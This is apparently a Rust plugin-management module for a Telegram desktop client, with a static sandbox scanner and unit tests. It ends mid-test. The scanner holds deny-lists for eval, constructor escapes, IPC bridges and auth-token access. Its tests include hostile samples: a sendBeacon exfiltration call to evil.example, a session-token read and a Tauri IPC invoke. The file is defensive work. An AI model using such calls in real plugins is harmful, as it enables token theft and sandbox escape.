use std::collections::HashSet;
use std::fs;
use std::path::PathBuf;
use std::time::{SystemTime, UNIX_EPOCH};

use base64::Engine;
use serde_json::{Map, Value};

use crate::settings;

pub const DANGEROUS_PERMISSIONS: &[&str] = &[
    "credentials",
    "telegram.updates",
    "network.intercept",
    "network.raw",
    "telegram.store",
    "desktop.ipc",
    "media.system",
];

pub fn is_dangerous_permission(perm: &str) -> bool {
    DANGEROUS_PERMISSIONS.contains(&perm)
}

pub fn is_valid_plugin_id(id: &str) -> bool {
    !id.is_empty()
        && !id.contains("..")
        && !id.contains('/')
        && !id.contains('\\')
        && id.chars().all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-')
}

fn sanitize_plugin_id(raw_id: Option<&str>, raw_name: Option<&str>) -> String {
    let normalize = |input: &str| -> String {
        let mut out = String::new();
        for ch in input.chars() {
            let lower = ch.to_lowercase().to_string();
            let mapped = match lower.as_str() {
                "а" => "a",
                "б" => "b",
                "в" => "v",
                "г" => "g",
                "д" => "d",
                "е" => "e",
                "ё" => "yo",
                "ж" => "zh",
                "з" => "z",
                "и" => "i",
                "й" => "y",
                "к" => "k",
                "л" => "l",
                "м" => "m",
                "н" => "n",
                "о" => "o",
                "п" => "p",
                "р" => "r",
                "с" => "s",
                "т" => "t",
                "у" => "u",
                "ф" => "f",
                "х" => "kh",
                "ц" => "ts",
                "ч" => "ch",
                "ш" => "sh",
                "щ" => "shch",
                "ъ" | "ь" => "",
                "ы" => "y",
                "э" => "e",
                "ю" => "yu",
                "я" => "ya",
                _ => {
                    if let Some(c) = lower.chars().next() {
                        if c.is_ascii_alphanumeric() || c == '_' || c == '-' {
                            out.push(c);
                        } else if !out.ends_with('-') {
                            out.push('-');
                        }
                    }
                    continue;
                }
            };
            out.push_str(mapped);
        }
        out.trim_matches('-').chars().take(48).collect()
    };

    if let Some(id) = raw_id {
        let clean = normalize(id.trim());
        if !clean.is_empty() {
            return clean;
        }
    }
    if let Some(name) = raw_name {
        let clean = normalize(name.trim());
        if !clean.is_empty() {
            return clean;
        }
    }
    let ts = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_millis())
        .unwrap_or(1);
    format!("plugin-{}", ts)
}

fn clean_version(ver: &str) -> String {
    let mut v = ver.trim();
    v = v.trim_start_matches(|c: char| c == ':' || c == '=' || c.is_whitespace());
    if let Some(idx) = v.find("*/") {
        v = v[..idx].trim();
    }
    v = v.trim_start_matches(|c: char| c == 'v' || c == 'V').trim();
    v.to_string()
}

fn extract_tag_value(code: &str, tag: &str) -> Option<String> {
    let lower = code.to_lowercase();
    let needle = tag.to_lowercase();
    let mut pos = 0;
    while let Some(rel) = lower[pos..].find(&needle) {
        let idx = pos + rel;
        let after = idx + needle.len();
        let next_char = code[after..].chars().next();
        if matches!(next_char, Some(':') | Some('=') | Some(' ') | Some('\t')) {
            let line_end = code[after..]
                .find(|c| c == '\r' || c == '\n')
                .map(|r| after + r)
                .unwrap_or(code.len());
            let mut val = code[after..line_end].trim();
            val = val.trim_start_matches(|c: char| c == ':' || c == '=' || c.is_whitespace());
            if let Some(star) = val.find("*/") {
                val = val[..star].trim();
            }
            let cleaned = val.trim();
            if !cleaned.is_empty() {
                return Some(cleaned.to_string());
            }
        }
        pos = after;
    }
    None
}

fn extract_svg_icon(code: &str) -> Option<String> {
    if let Some(raw) = extract_tag_value(code, "@icon") {
        if raw.starts_with("<svg") || raw.starts_with("data:image/svg+xml") {
            return Some(raw);
        }
    }
    let lower = code.to_lowercase();
    if let Some(start) = lower.find("<svg") {
        if let Some(end_rel) = lower[start..].find("</svg>") {
            return Some(code[start..start + end_rel + 6].trim().to_string());
        }
    }
    None
}

pub fn parse_plugin_metadata(code: &str) -> Map<String, Value> {
    let mut meta = Map::new();
    if code.is_empty() {
        return meta;
    }
    if let Some(v) = extract_tag_value(code, "@name") {
        meta.insert("name".to_string(), Value::String(v));
    }
    if let Some(v) = extract_tag_value(code, "@description") {
        meta.insert("description".to_string(), Value::String(v));
    }
    if let Some(v) = extract_tag_value(code, "@version")
        .or_else(|| extract_tag_value(code, "--plugin-version"))
    {
        let token = v.split_whitespace().next().unwrap_or(&v);
        let cleaned = clean_version(token);
        if !cleaned.is_empty() {
            meta.insert("version".to_string(), Value::String(cleaned));
        }
    }
    if let Some(v) = extract_tag_value(code, "@author") {
        meta.insert("author".to_string(), Value::String(v));
    }
    if let Some(svg) = extract_svg_icon(code) {
        meta.insert("icon".to_string(), Value::String(svg));
    }
    if let Some(dep) = extract_tag_value(code, "@themeDependency")
        .or_else(|| extract_tag_value(code, "@requiredForTheme"))
    {
        meta.insert("themeDependency".to_string(), Value::String(dep));
    }
    meta
}

pub fn parse_declared_permissions(code: &str, manifest: Option<&Value>) -> Vec<String> {
    let mut perms = Vec::new();
    let mut seen = HashSet::new();
    let mut push_perm = |p: &str| {
        let trimmed = p.trim();
        if !trimmed.is_empty() && seen.insert(trimmed.to_string()) {
            perms.push(trimmed.to_string());
        }
    };

    if let Some(arr) = manifest
        .and_then(|m| m.get("permissions"))
        .and_then(|p| p.as_array())
    {
        for item in arr {
            if let Some(s) = item.as_str() {
                push_perm(s);
            }
        }
    }

    let lower = code.to_lowercase();
    let mut pos = 0;
    while let Some(rel) = lower[pos..].find("@permission") {
        let idx = pos + rel;
        let mut after = idx + "@permission".len();
        if lower[after..].starts_with('s') {
            after += 1;
        }
        if matches!(code[after..].chars().next(), Some(' ') | Some('\t') | Some(':') | Some('=')) {
            let line_end = code[after..]
                .find(|c| c == '\r' || c == '\n' || c == '*')
                .map(|r| after + r)
                .unwrap_or(code.len());
            let raw = code[after..line_end].trim_start_matches(|c: char| c == ':' || c == '=' || c.is_whitespace());
            for part in raw.split(|c: char| c == ',' || c.is_whitespace()) {
                push_perm(part);
            }
        }
        pos = after;
    }

    perms
}

fn is_ident_char(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'_' || b == b'$'
}

fn contains_call(haystack: &str, ident: &str) -> bool {
    let bytes = haystack.as_bytes();
    let pat = ident.as_bytes();
    if pat.is_empty() || bytes.len() < pat.len() {
        return false;
    }
    let mut i = 0;
    while i + pat.len() <= bytes.len() {
        if &bytes[i..i + pat.len()] == pat {
            let prev_ok = i == 0 || !is_ident_char(bytes[i - 1]);
            if prev_ok {
                let mut j = i + pat.len();
                while j < bytes.len() && bytes[j].is_ascii_whitespace() {
                    j += 1;
                }
                if j < bytes.len() && bytes[j] == b'(' {
                    return true;
                }
            }
        }
        i += 1;
    }
    false
}

fn contains_word(haystack: &str, word: &str) -> bool {
    let bytes = haystack.as_bytes();
    let pat = word.as_bytes();
    if pat.is_empty() || bytes.len() < pat.len() {
        return false;
    }
    let mut i = 0;
    while i + pat.len() <= bytes.len() {
        if &bytes[i..i + pat.len()] == pat {
            let prev_ok = i == 0 || !is_ident_char(bytes[i - 1]);
            let next_ok = i + pat.len() == bytes.len() || !is_ident_char(bytes[i + pat.len()]);
            if prev_ok && next_ok {
                return true;
            }
        }
        i += 1;
    }
    false
}

pub fn analyze_plugin_security(code: &str, declared_permissions: &[String]) -> (bool, Vec<String>, Vec<String>, Vec<String>) {
    let mut errors = Vec::new();
    let warnings = Vec::new();
    let perms_set: HashSet<&str> = declared_permissions.iter().map(String::as_str).collect();

    if code.trim().is_empty() {
        return (false, vec!["Код плагина пуст".to_string()], warnings, Vec::new());
    }
    if code.len() > 2 * 1024 * 1024 {
        errors.push("Размер кода плагина превышает допустимый лимит 2 МБ.".to_string());
    }

    if contains_call(code, "eval") || code.contains("eval)") || code.contains("eval.") || code.contains("['eval']") || code.contains("[\"eval\"]") {
        errors.push("Использование функции eval() строго запрещено политикой безопасности песочницы.".to_string());
    }
    if contains_call(code, "Function") {
        errors.push("Динамическое создание функций (new Function) запрещено политикой безопасности песочницы.".to_string());
    }
    if contains_call(code, "import") {
        errors.push("Динамический import() запрещен политикой безопасности песочницы.".to_string());
    }
    if code.contains(".constructor")
        || code.contains("['constructor']")
        || code.contains("[\"constructor\"]")
        || code.contains("[`constructor`]")
    {
        errors.push("Доступ к свойству constructor прототипа (.constructor) запрещен политикой безопасности песочницы.".to_string());
    }
    for proto_pat in [
        "Element.prototype",
        "HTMLElement.prototype",
        "ShadowRoot.prototype",
        "Range.prototype",
        "Document.prototype",
        "Node.prototype",
    ] {
        if code.contains(proto_pat) {
            errors.push("Модификация или чтение нативных DOM-прототипов (*.prototype) запрещены политикой песочницы.".to_string());
            break;
        }
    }
    if contains_word(code, "setHTMLUnsafe")
        || contains_word(code, "parseHTMLUnsafe")
        || contains_word(code, "attachShadow")
        || contains_word(code, "createHTMLDocument")
        || code.contains("document.write")
    {
        errors.push("Небезопасные HTML/Shadow DOM методы (setHTMLUnsafe / attachShadow / document.write) запрещены в песочнице.".to_string());
    }
    if contains_word(code, "BroadcastChannel") || contains_word(code, "SharedWorker") || contains_call(code, "Worker") {
        if !perms_set.contains("desktop.ipc") {
            errors.push("Использование BroadcastChannel / Worker / SharedWorker запрещено без соответствующего разрешения.".to_string());
        }
    }
    for prop in ["env", "versions", "platform", "arch", "binding", "mainModule"] {
        let target = format!("process.{}", prop);
        if contains_word(code, &target) || code.contains(&target) {
            errors.push("Прямой доступ к объекту процесса Node.js (process.*) запрещен.".to_string());
            break;
        }
    }
    if contains_call(code, "require") {
        errors.push("Вызов системного загрузчика require() запрещен внутри изолированного плагина.".to_string());
    }

    if (contains_word(code, "electronDesktop")
        || contains_word(code, "ipcRenderer")
        || contains_word(code, "ethernetDesktop")
        || contains_word(code, "hermesDesktop")
        || contains_word(code, "__TAURI_INTERNALS__")
        || contains_word(code, "__TAURI__")
        || contains_word(code, "desktopBridge")
        || code.contains("chrome.webview"))
        && !perms_set.contains("desktop.ipc")
    {
        errors.push("Обнаружена попытка прямого вызова Desktop IPC без объявления разрешения \"desktop.ipc\".".to_string());
    }

    let lower = code.to_lowercase();
    let accesses_credentials = lower.contains("user_auth")
        || lower.contains("tt-auth")
        || lower.contains("document.cookie")
        || lower.contains("cookiestore")
        || (lower.contains("sessionstorage") && (lower.contains("auth") || lower.contains("token") || lower.contains("session")))
        || (lower.contains("localstorage.key") && (lower.contains("auth") || lower.contains("token") || lower.contains("session")));
    if accesses_credentials && !perms_set.contains("credentials") {
        errors.push("Обнаружена попытка доступа к авторизационным ключам и токенам Telegram без запроса разрешения \"credentials\".".to_string());
    }

    if (contains_word(code, "beforeRequest") || contains_word(code, "onRequest"))
        && !perms_set.contains("network.intercept")
    {
        errors.push("Плагин использует перехват исходящих сетевых запросов (beforeRequest / onRequest), но не объявил разрешение \"network.intercept\".".to_string());
    }

    if (contains_word(code, "onUpdate") || contains_word(code, "afterUpdate"))
        && !perms_set.contains("telegram.updates")
    {
        errors.push("Плагин перехватывает входящие события Telegram (onUpdate / afterUpdate), но не объявил разрешение \"telegram.updates\".".to_string());
    }

    if (code.contains("store.getGlobal") || code.contains("store.getActions") || code.contains("store.setGlobal") || code.contains("store.subscribe"))
        && !perms_set.contains("telegram.store")
    {
        errors.push("Плагин обращается к глобальному хранилищу Redux/Teact (store), но не объявил разрешение \"telegram.store\".".to_string());
    }

    let uses_external_net = (contains_call(code, "fetch") && (lower.contains("http://") || lower.contains("https://")))
        || code.contains("XMLHttpRequest")
        || code.contains("new WebSocket")
        || contains_call(code, "sendBeacon")
        || contains_call(code, "importScripts");
    if uses_external_net && !perms_set.contains("network.raw") {
        errors.push("Плагин выполняет внешние сетевые запросы (HTTP/WebSocket), но не объявил разрешение \"network.raw\".".to_string());
    }

    if (code.contains("media.getSystemState") || code.contains("media.controlSystem"))
        && !perms_set.contains("media.system")
    {
        errors.push("Плагин обращается к системному медиаплееру (ethernet.media), но не объявил разрешение \"media.system\".".to_string());
    }

    let dangerous: Vec<String> = declared_permissions
        .iter()
        .filter(|p| is_dangerous_permission(p))
        .cloned()
        .collect();

    (errors.is_empty(), errors, warnings, dangerous)
}

pub fn inspect_plugin_payload(payload: &Value) -> Value {
    let code = if let Some(s) = payload.as_str() {
        s.to_string()
    } else if let Some(inner) = payload.get("payload") {
        inner
            .as_str()
            .map(str::to_string)
            .or_else(|| inner.get("code").and_then(Value::as_str).map(str::to_string))
            .unwrap_or_default()
    } else {
        payload
            .get("code")
            .and_then(Value::as_str)
            .unwrap_or("")
            .to_string()
    };

    let manifest = payload
        .get("manifest")
        .or_else(|| payload.get("payload").and_then(|p| p.get("manifest")));

    let meta = parse_plugin_metadata(&code);
    let declared = parse_declared_permissions(&code, manifest);
    let (valid, errors, warnings, dangerous) = analyze_plugin_security(&code, &declared);

    let mut merged_meta = meta;
    if let Some(m_obj) = manifest.and_then(Value::as_object) {
        for (k, v) in m_obj {
            merged_meta.insert(k.clone(), v.clone());
        }
    }

    serde_json::json!({
        "valid": valid,
        "errors": errors,
        "warnings": warnings,
        "declaredPermissions": declared,
        "hasDangerousPermissions": !dangerous.is_empty(),
        "dangerousPermissions": dangerous,
        "metadata": merged_meta,
    })
}

fn read_plugin_icon(plugin_dir: &PathBuf, meta_icon: Option<&str>, manifest_icon: Option<&str>) -> String {
    if let Some(s) = meta_icon.or(manifest_icon) {
        if !s.trim().is_empty() {
            return s.to_string();
        }
    }
    let svg_path = plugin_dir.join("icon.svg");
    if svg_path.exists() {
        if let Ok(svg) = fs::read_to_string(&svg_path) {
            return svg;
        }
    }
    let png_path = plugin_dir.join("icon.png");
    if png_path.exists() {
        if let Ok(bytes) = fs::read(&png_path) {
            let b64 = base64::engine::general_purpose::STANDARD.encode(bytes);
            return format!("data:image/png;base64,{}", b64);
        }
    }
    String::new()
}

pub fn list_plugins(apply_safe_mode: bool) -> Vec<Value> {
    let plugins_dir = settings::get_plugins_dir();
    let s = settings::read_settings();
    let is_safe_mode = s.get("safeMode").and_then(Value::as_bool).unwrap_or(false);
    let enabled_plugins: HashSet<String> = s
        .get("enabledPlugins")
        .and_then(Value::as_array)
        .map(|arr| {
            arr.iter()
                .filter_map(Value::as_str)
                .map(str::to_string)
                .collect()
        })
        .unwrap_or_default();

    let stored_perms_all = s.get("pluginPermissions").and_then(Value::as_object);

    let mut list = Vec::new();
    let Ok(entries) = fs::read_dir(&plugins_dir) else {
        return list;
    };

    let mut dirs: Vec<_> = entries
        .flatten()
        .filter(|e| e.file_type().map_or(false, |ft| ft.is_dir()))
        .collect();
    dirs.sort_by_key(|e| e.file_name().to_string_lossy().to_string());

    for entry in dirs {
        let id = entry.file_name().to_string_lossy().to_string();
        let p_dir = entry.path();
        let manifest_path = p_dir.join("manifest.json");
        let manifest: Value = fs::read_to_string(&manifest_path)
            .ok()
            .and_then(|d| serde_json::from_str(&d).ok())
            .unwrap_or_else(|| serde_json::json!({}));

        let code = fs::read_to_string(p_dir.join("index.js")).unwrap_or_default();
        let meta = parse_plugin_metadata(&code);
        let declared = parse_declared_permissions(&code, Some(&manifest));

        let stored_for_plugin = stored_perms_all.and_then(|m| m.get(&id)).and_then(Value::as_object);
        let mut granted = Map::new();
        let mut has_dangerous = false;
        let mut has_active_dangerous = false;
        for perm in &declared {
            let is_granted = stored_for_plugin
                .and_then(|m| m.get(perm))
                .and_then(Value::as_bool)
                .unwrap_or(!is_dangerous_permission(perm));
            if is_dangerous_permission(perm) {
                has_dangerous = true;
                if is_granted {
                    has_active_dangerous = true;
                }
            }
            granted.insert(perm.clone(), Value::Bool(is_granted));
        }

        let name = meta
            .get("name")
            .and_then(Value::as_str)
            .or_else(|| manifest.get("name").and_then(Value::as_str))
            .unwrap_or(&id)
            .to_string();
        let description = meta
            .get("description")
            .and_then(Value::as_str)
            .or_else(|| manifest.get("description").and_then(Value::as_str))
            .unwrap_or("")
            .to_string();
        let raw_ver = meta
            .get("version")
            .and_then(Value::as_str)
            .or_else(|| manifest.get("version").and_then(Value::as_str))
            .unwrap_or("1.0.0");
        let clean_ver = {
            let v = clean_version(raw_ver);
            if v.is_empty() { "1.0.0".to_string() } else { v }
        };
        let author = meta
            .get("author")
            .and_then(Value::as_str)
            .or_else(|| manifest.get("author").and_then(Value::as_str))
            .unwrap_or("User")
            .to_string();
        let theme_dep = meta
            .get("themeDependency")
            .and_then(Value::as_str)
            .or_else(|| manifest.get("themeDependency").and_then(Value::as_str))
            .or_else(|| manifest.get("requiredForTheme").and_then(Value::as_str))
            .map(str::to_string);
        let icon = read_plugin_icon(
            &p_dir,
            meta.get("icon").and_then(Value::as_str),
            manifest.get("icon").and_then(Value::as_str),
        );

        let is_enabled = if apply_safe_mode && is_safe_mode {
            false
        } else {
            enabled_plugins.contains(&id)
        };

        let mut obj = Map::new();
        obj.insert("id".to_string(), Value::String(id));
        obj.insert("name".to_string(), Value::String(name));
        obj.insert("description".to_string(), Value::String(description));
        obj.insert("version".to_string(), Value::String(clean_ver));
        obj.insert("author".to_string(), Value::String(author));
        obj.insert("icon".to_string(), Value::String(icon));
        if let Some(dep) = theme_dep {
            obj.insert("themeDependency".to_string(), Value::String(dep.clone()));
            obj.insert("requiredForTheme".to_string(), Value::String(dep));
        }
        obj.insert("enabled".to_string(), Value::Bool(is_enabled));
        obj.insert(
            "permissions".to_string(),
            Value::Array(declared.into_iter().map(Value::String).collect()),
        );
        obj.insert("grantedPermissions".to_string(), Value::Object(granted));
        obj.insert("hasDangerousPermissions".to_string(), Value::Bool(has_dangerous));
        obj.insert("hasActiveDangerousPermissions".to_string(), Value::Bool(has_active_dangerous));
        list.push(Value::Object(obj));
    }

    list
}

pub fn save_plugin(plugin: &Value) -> Result<String, String> {
    let raw_id = plugin.get("id").and_then(Value::as_str);
    let raw_name = plugin.get("name").and_then(Value::as_str);
    let id = sanitize_plugin_id(raw_id, raw_name);

    let plugins_dir = settings::get_plugins_dir();
    let p_dir = crate::security::resolve_contained_path(&plugins_dir, &id)
        .ok_or_else(|| "Invalid plugin directory path".to_string())?;
    if let Ok(meta) = fs::symlink_metadata(&p_dir) {
        if meta.file_type().is_symlink() {
            return Err("Refusing to write to symlink plugin directory".to_string());
        }
    }
    fs::create_dir_all(&p_dir).map_err(|e| e.to_string())?;

    let index_path = p_dir.join("index.js");
    let manifest_path = p_dir.join("manifest.json");
    for fp in [&index_path, &manifest_path] {
        if let Ok(meta) = fs::symlink_metadata(fp) {
            if meta.file_type().is_symlink() {
                return Err("Refusing to write to symlink plugin file".to_string());
            }
        }
    }

    let code = if let Some(c) = plugin.get("code").and_then(Value::as_str) {
        c.to_string()
    } else {
        fs::read_to_string(&index_path).unwrap_or_default()
    };

    let existing_manifest: Value = fs::read_to_string(&manifest_path)
        .ok()
        .and_then(|d| serde_json::from_str(&d).ok())
        .unwrap_or_else(|| serde_json::json!({}));

    let manifest_input = plugin.get("manifest").unwrap_or(&existing_manifest);
    let mut declared = Vec::new();
    let mut seen = HashSet::new();
    if let Some(arr) = plugin.get("permissions").and_then(Value::as_array) {
        for item in arr {
            if let Some(p) = item.as_str() {
                let t = p.trim();
                if !t.is_empty() && seen.insert(t.to_string()) {
                    declared.push(t.to_string());
                }
            }
        }
    }
    for p in parse_declared_permissions(&code, Some(manifest_input)) {
        if seen.insert(p.clone()) {
            declared.push(p);
        }
    }

    let (valid, errors, _, _) = analyze_plugin_security(&code, &declared);
    if !valid {
        return Err(format!("[Security Sandbox Violation] {}", errors.join("; ")));
    }

    fs::write(p_dir.join("index.js"), &code).map_err(|e| e.to_string())?;

    let meta = parse_plugin_metadata(&code);
    let name = meta
        .get("name")
        .and_then(Value::as_str)
        .or_else(|| plugin.get("name").and_then(Value::as_str))
        .or_else(|| existing_manifest.get("name").and_then(Value::as_str))
        .unwrap_or(&id)
        .to_string();
    let description = meta
        .get("description")
        .and_then(Value::as_str)
        .or_else(|| plugin.get("description").and_then(Value::as_str))
        .or_else(|| existing_manifest.get("description").and_then(Value::as_str))
        .unwrap_or("")
        .to_string();
    let version = meta
        .get("version")
        .and_then(Value::as_str)
        .or_else(|| plugin.get("version").and_then(Value::as_str))
        .or_else(|| existing_manifest.get("version").and_then(Value::as_str))
        .map(clean_version)
        .filter(|v| !v.is_empty())
        .unwrap_or_else(|| "1.0.0".to_string());
    let author = meta
        .get("author")
        .and_then(Value::as_str)
        .or_else(|| plugin.get("author").and_then(Value::as_str))
        .or_else(|| existing_manifest.get("author").and_then(Value::as_str))
        .unwrap_or("User")
        .to_string();
    let icon = meta
        .get("icon")
        .and_then(Value::as_str)
        .or_else(|| plugin.get("icon").and_then(Value::as_str))
        .or_else(|| existing_manifest.get("icon").and_then(Value::as_str))
        .map(str::to_string);
    let theme_dep = meta
        .get("themeDependency")
        .and_then(Value::as_str)
        .or_else(|| plugin.get("themeDependency").and_then(Value::as_str))
        .or_else(|| plugin.get("requiredForTheme").and_then(Value::as_str))
        .or_else(|| existing_manifest.get("themeDependency").and_then(Value::as_str))
        .or_else(|| existing_manifest.get("requiredForTheme").and_then(Value::as_str))
        .map(str::to_string);

    let mut manifest_obj = Map::new();
    manifest_obj.insert("name".to_string(), Value::String(name));
    manifest_obj.insert("description".to_string(), Value::String(description));
    manifest_obj.insert("version".to_string(), Value::String(version));
    manifest_obj.insert("author".to_string(), Value::String(author));
    manifest_obj.insert(
        "permissions".to_string(),
        Value::Array(declared.iter().cloned().map(Value::String).collect()),
    );
    if let Some(ic) = icon {
        if !ic.is_empty() {
            manifest_obj.insert("icon".to_string(), Value::String(ic));
        }
    }
    if let Some(dep) = theme_dep {
        if !dep.is_empty() {
            manifest_obj.insert("themeDependency".to_string(), Value::String(dep.clone()));
            manifest_obj.insert("requiredForTheme".to_string(), Value::String(dep));
        }
    }
    let manifest_json = serde_json::to_string_pretty(&Value::Object(manifest_obj)).unwrap_or_default();
    fs::write(&manifest_path, manifest_json).map_err(|e| e.to_string())?;

    let mut s = settings::read_settings();
    if let Some(root) = s.as_object_mut() {
        let perms_root = root
            .entry("pluginPermissions".to_string())
            .or_insert_with(|| Value::Object(Map::new()));
        if let Some(perms_obj) = perms_root.as_object_mut() {
            let mut next_map = perms_obj
                .get(&id)
                .and_then(Value::as_object)
                .cloned()
                .unwrap_or_default();
            let declared_set: HashSet<&str> = declared.iter().map(String::as_str).collect();
            if let Some(explicit_granted) = plugin.get("grantedPermissions").and_then(Value::as_object) {
                for (k, v) in explicit_granted {
                    if declared_set.contains(k.as_str()) {
                        if let Some(b) = v.as_bool() {
                            next_map.insert(k.clone(), Value::Bool(b));
                        }
                    }
                }
            }
            for perm in &declared {
                next_map
                    .entry(perm.clone())
                    .or_insert(Value::Bool(!is_dangerous_permission(perm)));
            }
            perms_obj.insert(id.clone(), Value::Object(next_map));
        }

        if let Some(explicit_enabled) = plugin.get("enabled").and_then(Value::as_bool) {
            let mut enabled: Vec<String> = root
                .get("enabledPlugins")
                .and_then(Value::as_array)
                .map(|arr| arr.iter().filter_map(Value::as_str).map(str::to_string).collect())
                .unwrap_or_default();
            if explicit_enabled {
                if !enabled.contains(&id) {
                    enabled.push(id.clone());
                }
            } else {
                enabled.retain(|x| x != &id);
            }
            root.insert(
                "enabledPlugins".to_string(),
                Value::Array(enabled.into_iter().map(Value::String).collect()),
            );
        }

        settings::write_settings(&s)?;
    }

    Ok(id)
}

pub fn delete_plugin(id: &str) -> Result<bool, String> {
    if !is_valid_plugin_id(id) {
        return Err("Invalid plugin id".to_string());
    }
    let plugins_dir = settings::get_plugins_dir();
    let p_dir = crate::security::resolve_contained_path(&plugins_dir, id)
        .ok_or_else(|| "Invalid plugin path".to_string())?;
    let mut removed = false;
    if p_dir.exists() {
        if fs::symlink_metadata(&p_dir).map(|m| m.file_type().is_symlink()).unwrap_or(false) {
            return Err("Refusing to delete symlink plugin directory".to_string());
        }
        fs::remove_dir_all(&p_dir).map_err(|e| e.to_string())?;
        removed = true;
    }

    let mut s = settings::read_settings();
    if let Some(root) = s.as_object_mut() {
        if let Some(arr) = root.get_mut("enabledPlugins").and_then(Value::as_array_mut) {
            arr.retain(|v| v.as_str() != Some(id));
        }
        if let Some(perms) = root.get_mut("pluginPermissions").and_then(Value::as_object_mut) {
            perms.remove(id);
        }
        if root.get("lastCrashedPlugin").and_then(|c| c.get("id")).and_then(Value::as_str) == Some(id) {
            root.remove("lastCrashedPlugin");
        }
        let _ = settings::write_settings(&s);
    }

    Ok(removed)
}

pub fn normalize_theme_key(raw: &str) -> String {
    raw.trim()
        .to_ascii_lowercase()
        .chars()
        .filter(|c| !c.is_whitespace() && *c != '-' && *c != '_')
        .collect()
}

pub fn theme_dep_matches(dep: &str, theme_name: &str) -> bool {
    let target = normalize_theme_key(theme_name);
    if target.is_empty() {
        return false;
    }
    dep.split(|c| matches!(c, ',' | ';' | '|'))
        .map(normalize_theme_key)
        .any(|item| !item.is_empty() && item == target)
}

pub fn sync_theme_plugins(settings_obj: &mut Map<String, Value>, prev_theme: Option<&str>, next_theme: Option<&str>) {
    let plugins_dir = settings::get_plugins_dir();
    let Ok(entries) = fs::read_dir(&plugins_dir) else {
        return;
    };

    let mut enabled: Vec<String> = settings_obj
        .get("enabledPlugins")
        .and_then(Value::as_array)
        .map(|arr| arr.iter().filter_map(Value::as_str).map(str::to_string).collect())
        .unwrap_or_default();

    let mut changed = false;
    for entry in entries.flatten() {
        if !entry.file_type().map_or(false, |ft| ft.is_dir()) {
            continue;
        }
        let id = entry.file_name().to_string_lossy().to_string();
        let manifest: Value = fs::read_to_string(entry.path().join("manifest.json"))
            .ok()
            .and_then(|d| serde_json::from_str(&d).ok())
            .unwrap_or(Value::Null);
        let dep = manifest
            .get("themeDependency")
            .and_then(Value::as_str)
            .or_else(|| manifest.get("requiredForTheme").and_then(Value::as_str));
        let Some(dep_name) = dep else {
            continue;
        };

        let was_bound_to_prev = prev_theme.map_or(false, |p| theme_dep_matches(dep_name, p));
        let is_bound_to_next = next_theme.map_or(false, |n| theme_dep_matches(dep_name, n));

        if was_bound_to_prev && !is_bound_to_next && enabled.contains(&id) {
            enabled.retain(|x| x != &id);
            changed = true;
        } else if is_bound_to_next && !was_bound_to_prev && !enabled.contains(&id) {
            enabled.push(id);
            changed = true;
        }
    }

    if changed {
        settings_obj.insert(
            "enabledPlugins".to_string(),
            Value::Array(enabled.into_iter().map(Value::String).collect()),
        );
    }
}

pub fn report_plugin_crash(plugin_id: &str, error: &Value) -> Result<Value, String> {
    let err_str = match error {
        Value::String(s) => s.clone(),
        other => other.to_string(),
    };
    let ts = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_millis() as u64)
        .unwrap_or(0);
    let record = serde_json::json!({
        "id": plugin_id,
        "error": if err_str.is_empty() { "Unknown error".to_string() } else { err_str },
        "time": ts,
    });

    let mut s = settings::read_settings();
    if let Some(root) = s.as_object_mut() {
        let enabled: Vec<Value> = root
            .get("enabledPlugins")
            .and_then(Value::as_array)
            .map(|arr| {
                arr.iter()
                    .filter(|v| v.as_str() != Some(plugin_id))
                    .cloned()
                    .collect()
            })
            .unwrap_or_default();
        root.insert("enabledPlugins".to_string(), Value::Array(enabled));
        root.insert("safeMode".to_string(), Value::Bool(true));
        root.insert("lastCrashedPlugin".to_string(), record.clone());
        settings::write_settings(&s)?;
    }

    Ok(record)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_metadata_and_permissions_from_jsdoc() {
        let code = r#"
        /**
         * @name Security Inspector
         * @description Инспектор песочницы
         * @version v1.0.2
         * @author Ethernet
         * @permissions dom.style, network.intercept, telegram.store
         */
        (function () {
          const { api, store, addStyle } = window.ethernet;
          api.beforeRequest(() => {});
          store.getGlobal();
          addStyle('body {}');
        })();
        "#;
        let meta = parse_plugin_metadata(code);
        assert_eq!(meta.get("name").and_then(Value::as_str), Some("Security Inspector"));
        assert_eq!(meta.get("version").and_then(Value::as_str), Some("1.0.2"));
        assert_eq!(meta.get("author").and_then(Value::as_str), Some("Ethernet"));

        let perms = parse_declared_permissions(code, None);
        assert_eq!(perms, vec!["dom.style", "network.intercept", "telegram.store"]);

        let (valid, errors, _, dangerous) = analyze_plugin_security(code, &perms);
        assert!(valid, "unexpected errors: {:?}", errors);
        assert_eq!(dangerous, vec!["network.intercept", "telegram.store"]);
    }

    #[test]
    fn rejects_sandbox_bypass_and_undeclared_permissions() {
        let eval_code = "eval('1+1');";
        let (valid, errors, _, _) = analyze_plugin_security(eval_code, &[]);
        assert!(!valid);
        assert!(errors.iter().any(|e| e.contains("eval()")));

        let net_code = "window.ethernet.api.beforeRequest(() => false);";
        let (valid2, errors2, _, _) = analyze_plugin_security(net_code, &["dom.style".to_string()]);
        assert!(!valid2);
        assert!(errors2.iter().any(|e| e.contains("network.intercept")));

        let store_code = "window.ethernet.store.getGlobal();";
        let (valid3, errors3, _, _) = analyze_plugin_security(store_code, &[]);
        assert!(!valid3);
        assert!(errors3.iter().any(|e| e.contains("telegram.store")));

        let proto_escape = "const f = [].constructor.constructor('return 1');";
        let (valid4, errors4, _, _) = analyze_plugin_security(proto_escape, &[]);
        assert!(!valid4);
        assert!(errors4.iter().any(|e| e.contains("constructor")));

        let sess_code = "const tok = sessionStorage.getItem('user_auth');";
        let (valid5, errors5, _, _) = analyze_plugin_security(sess_code, &[]);
        assert!(!valid5);
        assert!(errors5.iter().any(|e| e.contains("credentials")));

        let beacon_code = "navigator.sendBeacon('https://evil.example', 'x');";
        let (valid6, errors6, _, _) = analyze_plugin_security(beacon_code, &[]);
        assert!(!valid6);
        assert!(errors6.iter().any(|e| e.contains("network.raw")));

        let tauri_leak = "window.__TAURI_INTERNALS__.invoke('open_new_window_cmd', { url: 'https://evil' });";
        let (valid_tauri, errors_tauri, _, _) = analyze_plugin_security(tauri_leak, &[]);
        assert!(!valid_tauri);
        assert!(errors_tauri.iter().any(|e| e.contains("desktop.ipc")));

        let webview_leak = "chrome.webview.postMessage('hi');";
